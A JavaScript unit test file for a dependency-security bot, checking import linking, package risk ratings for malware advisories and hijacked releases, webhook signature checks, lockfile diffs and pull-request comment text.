    linked("t/a.test.js", 'const { total } = require("../price.js");\nimport x from "./u";'),
    [
      ["price.js"],
      [
        "t/u.js",
        "t/u.ts",
        "t/u.mjs",
        "t/u.cjs",
        "t/u.tsx",
        "t/u.jsx",
        "t/u/index.js",
        "t/u/index.ts",
      ],
    ],
  );
  assert.deepEqual(linked("tests/test_a.py", "from app.core import f\nfrom .helpers import g"), [
    ["app/core.py", "app/core/__init__.py"],
    ["tests/helpers.py", "tests/helpers/__init__.py"],
  ]);
  assert.deepEqual(linked("README.md", 'require("./x")'), []);
}
// what the registries say, rated
{
  const now = Date.parse("2027-01-10T00:00:00Z"),
    base = { holes: [], advisories: [] };
  assert.equal(
    rate({ ...base, provenance: true, published: "2026-01-01T00:00:00Z" }, now).level,
    "ok",
  );
  const mal = rate(
    {
      ...base,
      holes: [{ ids: ["MAL-1"], cves: [], title: "Malicious code", level: 0, malware: true }],
    },
    now,
  );
  assert.equal(mal.level, "block");
  assert.match(mal.block[0], /MAL-1: Malicious code/);
  // the trace of a hijacked release: the earlier version was signed by its CI, this one is not, and it is new
  const hijack = rate(
    {
      ...base,
      provenance: false,
      published: "2027-01-09T12:00:00Z",
      scripts: ["postinstall: node x.js"],
      was: { version: "1.0.0", provenance: true, scripts: [] },
    },
    now,
  );
  assert.equal(hijack.level, "warn");
  assert.equal(hijack.warn.length, 3);
  assert.match(hijack.warn.join(" "), /1\.0\.0 was signed by its own CI/);
  assert.match(hijack.warn.join(" "), /new install script/);
  assert.match(hijack.warn.join(" "), /published today/);
  // OSV mirrors the GitHub advisory: counted once
  const one = rate(
    {
      ...base,
      advisories: [{ id: "GHSA-a", severity: "high", title: "x", malware: false }],
      holes: [{ ids: ["GHSA-a", "CVE-1"], cves: ["CVE-1"], title: "x", level: 3, malware: false }],
    },
    now,
  );
  assert.deepEqual(one.warn, ["serious advisories: GHSA-a high"]);
  assert.deepEqual(one.note, []);
  const g = { packages: { "a@1": { ...base, ...one }, "b@2": { ...base, ...mal } } };
  assert.match(guardLines(g)[0], /^MALWARE b@2/);
  assert.match(guardLines(g)[1], /^look {4}a@1/);
}
// which packages audit asks the registries about
{
  const have = [
    { name: "a", version: "1.2.0" },
    { name: "b", version: "2.0.0" },
    { name: "@s/c", version: "3.1.0" },
  ];
  assert.deepEqual(
    asked("npm", null, have, '{"dependencies":{"a":"^1"},"devDependencies":{"@s/c":"3"}}'),
    [have[0], have[2]],
  );
  assert.deepEqual(asked("npm", ["@s/c@^3", "b@latest"], have), [
    { name: "@s/c", version: "3.1.0" },
    { name: "b", version: "2.0.0" },
  ]);
  assert.deepEqual(asked("pip", null, [{ name: "Py_Yaml", version: "6" }], "py-yaml==6\n# x\n"), [
    { name: "Py_Yaml", version: "6" },
  ]);
  assert.deepEqual(asked("cargo", null, have, ""), []);
}
// Odgra Bot: webhook signatures and the packages a pull request changes
{
  const body = '{"zen":"x"}',
    good = "sha256=" + createHmac("sha256", "s3").update(body).digest("hex");
  assert.equal(await signed("s3", body, good), true);
  assert.equal(await signed("s4", body, good), false);
  assert.equal(await signed("s3", body + " ", good), false);
  assert.equal(await signed("", body, good), false);
  assert.equal(await signed("s3", body, "sha1=00"), false);
  const before = npmLock(
      JSON.stringify({
        packages: {
          "": {},
          "node_modules/a": { version: "1.0.0" },
          "node_modules/a/node_modules/b": { version: "2.0.0" },
        },
      }),
    ),
    after = npmLock(
      JSON.stringify({
        packages: {
          "node_modules/a": { version: "1.1.0" },
          "node_modules/a/node_modules/b": { version: "2.0.0" },
          "node_modules/@s/c": { version: "0.1.0" },
          "node_modules/l": { link: true, version: "9" },
        },
      }),
    );
  assert.deepEqual(changed(before, after), [
    { name: "a", version: "1.1.0", from: "1.0.0" },
    { name: "@s/c", version: "0.1.0", from: null },
  ]);
  assert.deepEqual(
    npmManifest('{"dependencies":{"x":"^1.2.3","y":"github:o/r","z":"~0.4.0-beta.1"}}'),
    { x: "1.2.3", z: "0.4.0-beta.1" },
  );
  assert.deepEqual(pipReqs("Requests[socks]==2.31.0\nflask>=3\n# c==1\nPyYAML == 6.0.1"), {
    requests: "2.31.0",
    pyyaml: "6.0.1",
  });
  const ok = { holes: [], advisories: [], block: [], warn: [], note: [], level: "ok" };
  const c = packagesComment([
    {
      file: "package-lock.json",
      kind: "npm",
      result: { packages: { "a@1.1.0": ok }, sources: ["osv"] },
    },
  ]);
  assert.match(c, /^<!-- odgra-bot:packages -->/);
  assert.match(c, /nothing known against them/);
  const bad = packagesComment([
    {
      file: "package.json",
      kind: "npm",
      guess: true,
      result: {
        packages: { "x@1": { ...ok, block: ["known malware (MAL-1)"], level: "block" } },
        sources: [],
      },
    },
  ]);
  assert.match(bad, /found known malware/);
  assert.match(bad, /versions as written in the manifest/);
}
// absolute paths of a GitHub runner, and words that only look like files
assert.deepEqual(
  named(
    "at T (/home/runner/work/app/app/test/a.test.js:5:4)\nat Test.run (node:internal/x:1:1)\nimport os.path",
  ),
  ["test/a.test.js"],
);
console.log("unit: all passed");
